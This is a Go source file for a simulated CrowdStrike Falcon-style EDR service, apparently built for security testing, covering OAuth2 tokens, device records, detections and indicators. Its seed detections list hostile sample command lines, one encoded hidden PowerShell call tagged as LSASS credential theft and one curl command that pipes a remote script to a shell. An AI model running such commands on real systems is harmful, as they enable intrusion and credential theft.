package edr

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"net/http"
	"strings"
	"sync"
	"time"

	"github.com/dustinnoe/simverse/internal/core"
	"github.com/dustinnoe/simverse/internal/store"
	"github.com/dustinnoe/simverse/internal/twins/saas/saasutil"
)

// Compile-time verification that Twin implements core.SaaSTwin and core.TelemetryAware.
var (
	_ core.SaaSTwin       = (*Twin)(nil)
	_ core.TelemetryAware = (*Twin)(nil)
)

// Twin implements the EDR / XDR Endpoint Security Control Plane SaaS twin
// emulating the CrowdStrike Falcon REST API (OAuth2, Hosts/Containment,
// Detections, IOC Management, and Real-Time Response).
type Twin struct {
	tld  string
	repo recordRepo
	auth *authManager

	mu        sync.Mutex
	telemetry *core.TelemetryBus
}

func defaultCredentials() []saasutil.Credential {
	return []saasutil.Credential{
		{
			ID:           "default-edr-oauth-client",
			Kind:         saasutil.AuthKindOAuthClient,
			ClientID:     DefaultClientID,
			ClientSecret: DefaultClientSecret,
			Owner:        "simverse-edr-client",
			Scopes: []string{
				"hosts:read", "hosts:write",
				"detections:read", "detections:write",
				"iocs:read", "iocs:write",
				"real-time-response:read", "real-time-response:write",
			},
		},
		{
			ID:    "default-edr-bearer-token",
			Kind:  saasutil.AuthKindBearer,
			Token: DefaultBearerToken,
			Owner: "simverse-edr-admin",
			Scopes: []string{
				"hosts:read", "hosts:write",
				"detections:read", "detections:write",
				"iocs:read", "iocs:write",
				"real-time-response:read", "real-time-response:write",
			},
		},
	}
}

// New creates a new CrowdStrike Falcon-style EDR SaaS twin.
// When st is non-nil, all mutable state is persisted in st.NewRepository("edr");
// when st is nil, an isolated in-memory repository is used.
func New(tld string, st *store.Store) *Twin {
	tld = strings.TrimSpace(tld)
	if tld == "" {
		tld = "simverse"
	}
	var repo recordRepo
	if st != nil {
		repo = st.NewRepository("edr")
	} else {
		repo = newMemRepo("edr")
	}
	return &Twin{
		tld:  tld,
		repo: repo,
		auth: newAuthManager(repo, defaultCredentials()),
	}
}

// Name returns the canonical Simverse SaaS twin name.
func (t *Twin) Name() string { return "edr" }

// Hostnames returns the virtual hostnames routed to the EDR twin.
func (t *Twin) Hostnames() []string {
	return []string{
		"edr." + t.tld,
		"falcon." + t.tld,
		"api.crowdstrike." + t.tld,
	}
}

// Handler returns the HTTP handler serving the CrowdStrike Falcon-style API.
func (t *Twin) Handler() http.Handler {
	return http.HandlerFunc(t.serveHTTP)
}

// SetTelemetryBus implements core.TelemetryAware.
func (t *Twin) SetTelemetryBus(bus *core.TelemetryBus) {
	t.mu.Lock()
	t.telemetry = bus
	t.mu.Unlock()
}

func (t *Twin) emitTelemetry(category, severity, message string, fields map[string]any) {
	t.mu.Lock()
	bus := t.telemetry
	t.mu.Unlock()
	if bus == nil {
		return
	}
	bus.Publish(core.TelemetryEvent{
		Source:   t.Name(),
		Category: category,
		Severity: severity,
		Protocol: "https",
		Message:  message,
		Fields:   fields,
	})
}

// Reset clears all persisted EDR records and minted tokens, restoring built-in defaults on next access.
func (t *Twin) Reset(ctx context.Context) error {
	t.mu.Lock()
	defer t.mu.Unlock()
	return t.repo.ClearTwin(ctx)
}

func (t *Twin) ensureBootstrappedLocked(ctx context.Context) error {
	var meta twinMeta
	err := t.repo.Get(ctx, kindMeta, "state", &meta)
	if err == nil && meta.Bootstrapped {
		return nil
	}
	if err != nil && !errors.Is(err, store.ErrNotFound) {
		return err
	}

	now := store.NowUTC()
	for _, d := range t.defaultDevices(now) {
		if err := t.repo.Put(ctx, kindDevice, d.DeviceID, d); err != nil {
			return err
		}
		rt := defaultRuntimeForDevice(d, now)
		if err := t.repo.Put(ctx, kindHostRuntime, d.DeviceID, rt); err != nil {
			return err
		}
	}
	for _, det := range t.defaultDetections(now) {
		if err := t.repo.Put(ctx, kindDetection, det.DetectionID, det); err != nil {
			return err
		}
	}
	for _, ioc := range t.defaultIndicators(now) {
		if err := t.repo.Put(ctx, kindIndicator, ioc.ID, ioc); err != nil {
			return err
		}
	}
	return t.repo.Put(ctx, kindMeta, "state", twinMeta{Bootstrapped: true})
}

func (t *Twin) defaultDevices(now string) []Device {
	return []Device{
		{
			DeviceID:           "aid-ws01",
			CID:                DefaultCID,
			Hostname:           "ws01",
			PlatformName:       "Windows",
			OSVersion:          "Windows 11 Enterprise",
			OSBuild:            "22631",
			ProductTypeDesc:    "Workstation",
			LocalIP:            "10.42.10.21",
			ExternalIP:         "198.51.100.21",
			MACAddress:         "00-50-56-a1-00-21",
			MachineDomain:      "corp." + t.tld,
			SiteName:           "HQ-Office",
			OU:                 []string{"Workstations", "Finance"},
			AgentVersion:       "7.18.18704.0",
			Status:             "normal",
			Hidden:             false,
			FirstSeen:          now,
			LastSeen:           now,
			ModifiedTimestamp:  now,
			Tags:               []string{"SensorGroupingTags/Workstations", "SensorGroupingTags/Finance"},
			SystemManufacturer: "Dell Inc.",
			SystemProductName:  "Latitude 7440",
		},
		{
			DeviceID:           "aid-srv01",
			CID:                DefaultCID,
			Hostname:           "srv01",
			PlatformName:       "Linux",
			OSVersion:          "Ubuntu 24.04 LTS",
			KernelVersion:      "6.8.0-49-generic",
			ProductTypeDesc:    "Server",
			LocalIP:            "10.42.20.10",
			ExternalIP:         "198.51.100.10",
			MACAddress:         "00-50-56-a2-00-10",
			MachineDomain:      "prod." + t.tld,
			SiteName:           "US-East-DC",
			AgentVersion:       "7.18.17005.0",
			Status:             "normal",
			Hidden:             false,
			FirstSeen:          now,
			LastSeen:           now,
			ModifiedTimestamp:  now,
			Tags:               []string{"SensorGroupingTags/Production", "SensorGroupingTags/Linux"},
			SystemManufacturer: "QEMU",
			SystemProductName:  "Standard PC",
		},
		{
			DeviceID:           "aid-mac01",
			CID:                DefaultCID,
			Hostname:           "mac01",
			PlatformName:       "Mac",
			OSVersion:          "macOS 15.2",
			OSBuild:            "24C101",
			ProductTypeDesc:    "Workstation",
			LocalIP:            "10.42.10.55",
			ExternalIP:         "198.51.100.55",
			MACAddress:         "ac-de-48-00-11-55",
			MachineDomain:      "corp." + t.tld,
			SiteName:           "Remote",
			AgentVersion:       "7.18.18701.0",
			Status:             "normal",
			Hidden:             false,
			FirstSeen:          now,
			LastSeen:           now,
			ModifiedTimestamp:  now,
			Tags:               []string{"SensorGroupingTags/Engineering"},
			SystemManufacturer: "Apple Inc.",
			SystemProductName:  "MacBookPro18,3",
		},
	}
}

func (t *Twin) defaultDetections(now string) []Detection {
	return []Detection{
		{
			DetectionID:            "ldt:aid-ws01:100001",
			CID:                    DefaultCID,
			CreatedTimestamp:       now,
			UpdatedTimestamp:       now,
			FirstBehavior:          now,
			LastBehavior:           now,
			Status:                 "new",
			ShowInUI:               true,
			MaxConfidence:          95,
			MaxSeverity:            90,
			MaxSeverityDisplayName: "Critical",
			Device: DetectionDeviceSummary{
				DeviceID:     "aid-ws01",
				CID:          DefaultCID,
				Hostname:     "ws01",
				PlatformName: "Windows",
				OSVersion:    "Windows 11 Enterprise",
				LocalIP:      "10.42.10.21",
				ExternalIP:   "198.51.100.21",
				Status:       "normal",
				AgentVersion: "7.18.18704.0",
			},
			Behaviors: []DetectionBehavior{
				{
					BehaviorID:                    "beh-100001-1",
					Filename:                      "powershell.exe",
					Filepath:                      `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`,
					Cmdline:                       "powershell.exe -nop -w hidden -enc JABjAGwAaQBlAG4AdAA9AE4AZQB3AC0ATwBiAGoAZQBjAHQA",
					UserName:                      "jdoe",
					Tactic:                        "Credential Access",
					TacticID:                      "TA0006",
					Technique:                     "LSASS Memory",
					TechniqueID:                   "T1003.001",
					Scenario:                      "credential_theft",
					Severity:                      90,
					Confidence:                    95,
					Description:                   "Encoded PowerShell execution attempted memory access against lsass.exe.",
					Timestamp:                     now,
					ProcessID:                     "4820",
					ParentProcessID:               "2480",
					SHA256:                        "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
					PatternDispositionDescription: "Detection, standard detection.",
				},
			},
		},
		{
			DetectionID:            "ldt:aid-srv01:100002",
			CID:                    DefaultCID,
			CreatedTimestamp:       now,
			UpdatedTimestamp:       now,
			FirstBehavior:          now,
			LastBehavior:           now,
			Status:                 "new",
			ShowInUI:               true,
			MaxConfidence:          80,
			MaxSeverity:            70,
			MaxSeverityDisplayName: "High",
			Device: DetectionDeviceSummary{
				DeviceID:     "aid-srv01",
				CID:          DefaultCID,
				Hostname:     "srv01",
				PlatformName: "Linux",
				OSVersion:    "Ubuntu 24.04 LTS",
				LocalIP:      "10.42.20.10",
				ExternalIP:   "198.51.100.10",
				Status:       "normal",
				AgentVersion: "7.18.17005.0",
			},
			Behaviors: []DetectionBehavior{
				{
					BehaviorID:                    "beh-100002-1",
					Filename:                      "curl",
					Filepath:                      "/usr/bin/curl",
					Cmdline:                       "curl -s http://198.51.100.99/stage.sh | sh",
					UserName:                      "www-data",
					Tactic:                        "Command and Control",
					TacticID:                      "TA0011",
					Technique:                     "Application Layer Protocol",
					TechniqueID:                   "T1071.001",
					Scenario:                      "suspicious_activity",
					Severity:                      70,
					Confidence:                    80,
					Description:                   "Web service process downloaded and piped remote script to shell.",
					Timestamp:                     now,
					ProcessID:                     "4912",
					ParentProcessID:               "1420",
					PatternDispositionDescription: "Detection, standard detection.",
				},
			},
		},
	}
}

func (t *Twin) defaultIndicators(now string) []Indicator {
	return []Indicator{
		{
			ID:              "ioc-default-sha256-1",
			Type:            "sha256",
			Value:           "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
			Action:          "prevent",
			Severity:        "critical",
			Platforms:       []string{"windows", "linux", "mac"},
			AppliedGlobally: true,
			Description:     "Known credential-harvester dropper SHA-256 hash",
			Source:          "simverse-threat-intel",
			Tags:            []string{"malware", "baseline"},
			CreatedBy:       "simverse-edr-admin",
			CreatedOn:       now,
			ModifiedOn:      now,
		},
		{
			ID:              "ioc-default-domain-1",
			Type:            "domain",
			Value:           "c2.evil-example.test",
			Action:          "detect",
			Severity:        "high",
			Platforms:       []string{"windows", "linux", "mac"},
			AppliedGlobally: true,
			Description:     "Suspected adversary C2 beacon domain",
			Source:          "simverse-threat-intel",
			Tags:            []string{"c2", "baseline"},
			CreatedBy:       "simverse-edr-admin",
			CreatedOn:       now,
			ModifiedOn:      now,
		},
	}
}

// Seed populates custom credentials, hosts/devices, detections, IOC indicators,
// and optional RTR sessions from scenario configuration.
func (t *Twin) Seed(ctx context.Context, data map[string]any) error {
	t.mu.Lock()
	defer t.mu.Unlock()

	if len(data) == 0 {
		return t.ensureBootstrappedLocked(ctx)
	}

	if err := t.auth.SeedFromMap(ctx, data); err != nil {
		return fmt.Errorf("seed edr auth: %w", err)
	}

	raw, err := json.Marshal(data)
	if err != nil {
		return err
	}

	type seedDevice struct {
		Device
		ID        string        `json:"id"`
		Processes []HostProcess `json:"processes"`
		Files     []HostFile    `json:"files"`
	}
	type seedDetection struct {
		Detection
		ID       string `json:"id"`
		DeviceID string `json:"device_id"`
		Hostname string `json:"hostname"`
		ShowInUI *bool  `json:"show_in_ui"`
	}
	type seedIndicator struct {
		Indicator
		AppliedGlobally *bool `json:"applied_globally"`
	}

	var seed struct {
		Devices    []seedDevice    `json:"devices"`
		Hosts      []seedDevice    `json:"hosts"`
		Detections []seedDetection `json:"detections"`
		Detects    []seedDetection `json:"detects"`
		Indicators []seedIndicator `json:"indicators"`
		IOCs       []seedIndicator `json:"iocs"`
		Sessions   []RTRSession    `json:"rtr_sessions"`
	}
	if err := json.Unmarshal(raw, &seed); err != nil {
		return fmt.Errorf("decode edr seed: %w", err)
	}

	allDevices := append(seed.Devices, seed.Hosts...)
	allDetections := append(seed.Detections, seed.Detects...)
	allIndicators := append(seed.Indicators, seed.IOCs...)

	hasDomainData := len(allDevices) > 0 || len(allDetections) > 0 || len(allIndicators) > 0 || len(seed.Sessions) > 0
	if !hasDomainData {
		return t.ensureBootstrappedLocked(ctx)
	}

	now := store.NowUTC()
	deviceIndex := make(map[string]Device)

	for _, sd := range allDevices {
		d := sd.Device
		d.DeviceID = firstNonEmpty(d.DeviceID, sd.ID, "aid-"+saasutil.RandomID("", 6))
		if d.CID == "" {
			d.CID = DefaultCID
		}
		if d.Hostname == "" {
			d.Hostname = d.DeviceID
		}
		if d.PlatformName == "" {
			d.PlatformName = "Windows"
		}
		if d.OSVersion == "" {
			switch strings.ToLower(d.PlatformName) {
			case "linux":
				d.OSVersion = "Ubuntu 24.04 LTS"
			case "mac", "macos":
				d.PlatformName = "Mac"
				d.OSVersion = "macOS 15.2"
			default:
				d.OSVersion = "Windows 11 Enterprise"
			}
		}
		if d.AgentVersion == "" {
			d.AgentVersion = "7.18.18704.0"
		}
		if d.Status == "" {
			d.Status = "normal"
		}
		if d.FirstSeen == "" {
			d.FirstSeen = now
		}
		if d.LastSeen == "" {
			d.LastSeen = now
		}
		if d.ModifiedTimestamp == "" {
			d.ModifiedTimestamp = now
		}
		if err := t.repo.Put(ctx, kindDevice, d.DeviceID, d); err != nil {
			return err
		}
		deviceIndex[d.DeviceID] = d

		rt := defaultRuntimeForDevice(d, now)
		if len(sd.Processes) > 0 {
			rt.Processes = sd.Processes
		}
		if len(sd.Files) > 0 {
			rt.Files = sd.Files
		}
		if err := t.repo.Put(ctx, kindHostRuntime, d.DeviceID, rt); err != nil {
			return err
		}
	}

	for _, sdet := range allDetections {
		det := sdet.Detection
		det.DetectionID = firstNonEmpty(det.DetectionID, sdet.ID, "ldt:"+firstNonEmpty(sdet.DeviceID, det.Device.DeviceID, "aid-unknown")+":"+saasutil.RandomID("", 4))
		if det.CID == "" {
			det.CID = DefaultCID
		}
		if det.Status == "" {
			det.Status = "new"
		}
		if sdet.ShowInUI != nil {
			det.ShowInUI = *sdet.ShowInUI
		} else {
			det.ShowInUI = true
		}
		if det.CreatedTimestamp == "" {
			det.CreatedTimestamp = now
		}
		if det.UpdatedTimestamp == "" {
			det.UpdatedTimestamp = det.CreatedTimestamp
		}
		if det.FirstBehavior == "" {
			det.FirstBehavior = det.CreatedTimestamp
		}
		if det.LastBehavior == "" {
			det.LastBehavior = det.CreatedTimestamp
		}
		devID := firstNonEmpty(det.Device.DeviceID, sdet.DeviceID)
		if devID != "" {
			det.Device.DeviceID = devID
			if d, ok := deviceIndex[devID]; ok {
				det.Device = deviceToSummary(d)
			} else {
				var existing Device
				if err := t.repo.Get(ctx, kindDevice, devID, &existing); err == nil {
					det.Device = deviceToSummary(existing)
				}
			}
		}
		if det.Device.Hostname == "" && sdet.Hostname != "" {
			det.Device.Hostname = sdet.Hostname
		}
		if det.Device.CID == "" {
			det.Device.CID = det.CID
		}
		if det.MaxSeverity == 0 {
			for _, b := range det.Behaviors {
				if b.Severity > det.MaxSeverity {
					det.MaxSeverity = b.Severity
				}
			}
			if det.MaxSeverity == 0 {
				det.MaxSeverity = 70
			}
		}
		if det.MaxConfidence == 0 {
			det.MaxConfidence = 80
		}
		if det.MaxSeverityDisplayName == "" {
			det.MaxSeverityDisplayName = severityDisplayName(det.MaxSeverity)
		}
		for i := range det.Behaviors {
			if det.Behaviors[i].BehaviorID == "" {
				det.Behaviors[i].BehaviorID = fmt.Sprintf("beh-%s-%d", saasutil.RandomID("", 4), i+1)
			}
			if det.Behaviors[i].Timestamp == "" {
				det.Behaviors[i].Timestamp = det.CreatedTimestamp
			}
		}
		if det.Behaviors == nil {
			det.Behaviors = []DetectionBehavior{}
		}
		if err := t.repo.Put(ctx, kindDetection, det.DetectionID, det); err != nil {
			return err
		}
	}

	for _, si := range allIndicators {
		ioc := si.Indicator
		ioc.ID = firstNonEmpty(ioc.ID, "ioc-"+saasutil.RandomID("", 6))
		ioc.Type = strings.ToLower(strings.TrimSpace(ioc.Type))
		ioc.Value = normalizeIOCValue(ioc.Type, ioc.Value)
		ioc.Action = strings.ToLower(strings.TrimSpace(ioc.Action))
		if ioc.Action == "" {
			ioc.Action = "detect"
		}
		if ioc.Severity == "" {
			ioc.Severity = "medium"
		}
		if len(ioc.Platforms) == 0 {
			ioc.Platforms = []string{"windows", "linux", "mac"}
		}
		if si.AppliedGlobally != nil {
			ioc.AppliedGlobally = *si.AppliedGlobally
		} else {
			ioc.AppliedGlobally = true
		}
		if ioc.CreatedOn == "" {
			ioc.CreatedOn = now
		}
		if ioc.ModifiedOn == "" {
			ioc.ModifiedOn = now
		}
		if ioc.CreatedBy == "" {
			ioc.CreatedBy = "simverse-seed"
		}
		if err := t.repo.Put(ctx, kindIndicator, ioc.ID, ioc); err != nil {
			return err
		}
	}

	for _, sess := range seed.Sessions {
		if sess.SessionID == "" {
			sess.SessionID = store.NewUUIDv7()
		}
		if sess.CreatedAt == "" {
			sess.CreatedAt = now
		}
		if sess.UpdatedAt == "" {
			sess.UpdatedAt = now
		}
		if sess.Scripts == nil {
			sess.Scripts = []string{}
		}
		sess.Complete = true
		if err := t.repo.Put(ctx, kindRTRSession, sess.SessionID, sess); err != nil {
			return err
		}
	}

	return t.repo.Put(ctx, kindMeta, "state", twinMeta{Bootstrapped: true})
}

func deviceToSummary(d Device) DetectionDeviceSummary {
	return DetectionDeviceSummary{
		DeviceID:     d.DeviceID,
		CID:          d.CID,
		Hostname:     d.Hostname,
		PlatformName: d.PlatformName,
		OSVersion:    d.OSVersion,
		LocalIP:      d.LocalIP,
		ExternalIP:   d.ExternalIP,
		Status:       d.Status,
		AgentVersion: d.AgentVersion,
	}
}

// ---------- Routing & OAuth2 ----------

func (t *Twin) serveHTTP(w http.ResponseWriter, r *http.Request) {
	start := time.Now()
	path := strings.TrimSuffix(r.URL.Path, "/")
	if path == "" {
		path = "/"
	}

	// Unauthenticated health endpoints
	if (path == "/" || path == "/health") && r.Method == http.MethodGet {
		saasutil.WriteJSON(w, http.StatusOK, map[string]any{
			"status":  "ok",
			"service": "edr",
		})
		return
	}

	// OAuth 2.0 endpoints
	switch path {
	case "/oauth2/token":
		t.handleOAuth2Token(w, r, start)
		return
	case "/oauth2/revoke":
		t.handleOAuth2Revoke(w, r, start)
		return
	}

	// All remaining API routes require valid Authorization: Bearer <token>.
	cred, ok := t.authenticateBearer(r)
	if !ok {
		writeUnauthorized(w, start)
		return
	}

	switch path {
	// Host Management & Containment
	case "/devices/queries/devices/v1", "/devices/queries/devices-scroll/v1":
		t.handleQueryDevices(w, r, start, false)
	case "/devices/queries/devices-hidden/v1":
		t.handleQueryDevices(w, r, start, true)
	case "/devices/entities/devices/v2":
		t.handleGetDevicesEntities(w, r, start)
	case "/devices/entities/devices-actions/v2":
		t.handleDevicesActions(w, r, start, cred)

	// Detections & Alerts
	case "/detects/queries/detects/v1":
		t.handleQueryDetections(w, r, start)
	case "/detects/entities/summaries/GET/v1":
		t.handleDetectionSummaries(w, r, start)
	case "/detects/entities/detects/v2":
		t.handlePatchDetections(w, r, start, cred)

	// IOC Management
	case "/iocs/queries/indicators/v1":
		t.handleQueryIndicators(w, r, start)
	case "/iocs/entities/indicators/v1":
		t.handleIndicatorsEntities(w, r, start, cred)

	// Real-Time Response (RTR)
	case "/real-time-response/entities/sessions/v1":
		t.handleRTRSessions(w, r, start, cred)
	case "/real-time-response/entities/active-responder-command/v1":
		t.handleRTRActiveResponderCommand(w, r, start, cred)

	default:
		writeFalconError(w, start, http.StatusNotFound, http.StatusNotFound, "endpoint not found: "+r.URL.Path)
	}
}

func (t *Twin) authenticateBearer(r *http.Request) (saasutil.Credential, bool) {
	tok, ok := saasutil.ExtractBearer(r)
	if !ok {
		return saasutil.Credential{}, false
	}
	return t.auth.ValidateBearer(r.Context(), tok)
}

func (t *Twin) handleOAuth2Token(w http.ResponseWriter, r *http.Request, start time.Time) {
	if r.Method != http.MethodPost {
		writeFalconError(w, start, http.StatusMethodNotAllowed, http.StatusMethodNotAllowed, "method not allowed")
		return
	}
	params, err := saasutil.ParseFormOrJSON(r)
	if err != nil {
		writeFalconError(w, start, http.StatusBadRequest, http.StatusBadRequest, "malformed token request body")
		return
	}

	grantType := saasutil.StringParam(params, "grant_type")
	if grantType != "" && grantType != "client_credentials" {
		writeFalconError(w, start, http.StatusBadRequest, http.StatusBadRequest, "unsupported grant_type: "+grantType)
		return
	}

	clientID := saasutil.StringParam(params, "client_id")
	clientSecret := saasutil.StringParam(params, "client_secret")
	if basicUser, basicPass, ok := saasutil.ExtractBasic(r); ok {
		if clientID == "" {
			clientID = basicUser
		}
		if clientSecret == "" {
			clientSecret = basicPass
		}
	}

	client, valid := t.auth.ValidateClient(r.Context(), clientID, clientSecret)
	if !valid {
		writeUnauthorized(w, start)
		return
	}

	const expiresIn = 1799
	accessTok := saasutil.RandomID("cs_sim_", 24)
	expAt := time.Now().UTC().Add(time.Duration(expiresIn) * time.Second).Format(time.RFC3339)

	t.mu.Lock()
	err = t.auth.Put(r.Context(), saasutil.Credential{
		ID:        store.NewUUIDv7(),
		Kind:      saasutil.AuthKindOAuthAccess,
		Token:     accessTok,
		ClientID:  client.ClientID,
		Owner:     firstNonEmpty(client.Owner, client.ClientID),
		Scopes:    client.Scopes,
		ExpiresAt: expAt,
	})
	t.mu.Unlock()
	if err != nil {
		writeFalconError(w, start, http.StatusInternalServerError, http.StatusInternalServerError, "failed to persist token")
		return
	}

	saasutil.WriteJSON(w, http.StatusOK, map[string]any{
		"access_token": accessTok,
		"token_type":   "bearer",
		"expires_in":   expiresIn,
	})
}

func (t *Twin) handleOAuth2Revoke(w http.ResponseWriter, r *http.Request, start time.Time) {
	if r.Method != http.MethodPost {
		writeFalconError(w, start, http.StatusMethodNotAllowed, http.StatusMethodNotAllowed, "method not allowed")
		return
	}
	params, err := saasutil.ParseFormOrJSON(r)
	if err != nil {
		writeFalconError(w, start, http.StatusBadRequest, http.StatusBadRequest, "malformed revoke request body")
		return
	}

	clientID := saasutil.StringParam(params, "client_id")
	clientSecret := saasutil.StringParam(params, "client_secret")
	if basicUser, basicPass, ok := saasutil.ExtractBasic(r); ok {
		if clientID == "" {
			clientID = basicUser
		}
		if clientSecret == "" {
			clientSecret = basicPass
		}
	}
	if _, valid := t.auth.ValidateClient(r.Context(), clientID, clientSecret); !valid {
		writeUnauthorized(w, start)
		return
	}

	tok := saasutil.StringParam(params, "token")
	if tok == "" {
		writeFalconError(w, start, http.StatusBadRequest, http.StatusBadRequest, "token is required")
		return
	}

	t.mu.Lock()
	_, err = t.auth.RevokeToken(r.Context(), tok)
	t.mu.Unlock()
	if err != nil {
		writeFalconError(w, start, http.StatusInternalServerError, http.StatusInternalServerError, "failed to revoke token")
		return
	}
	saasutil.WriteJSON(w, http.StatusOK, map[string]any{})
}
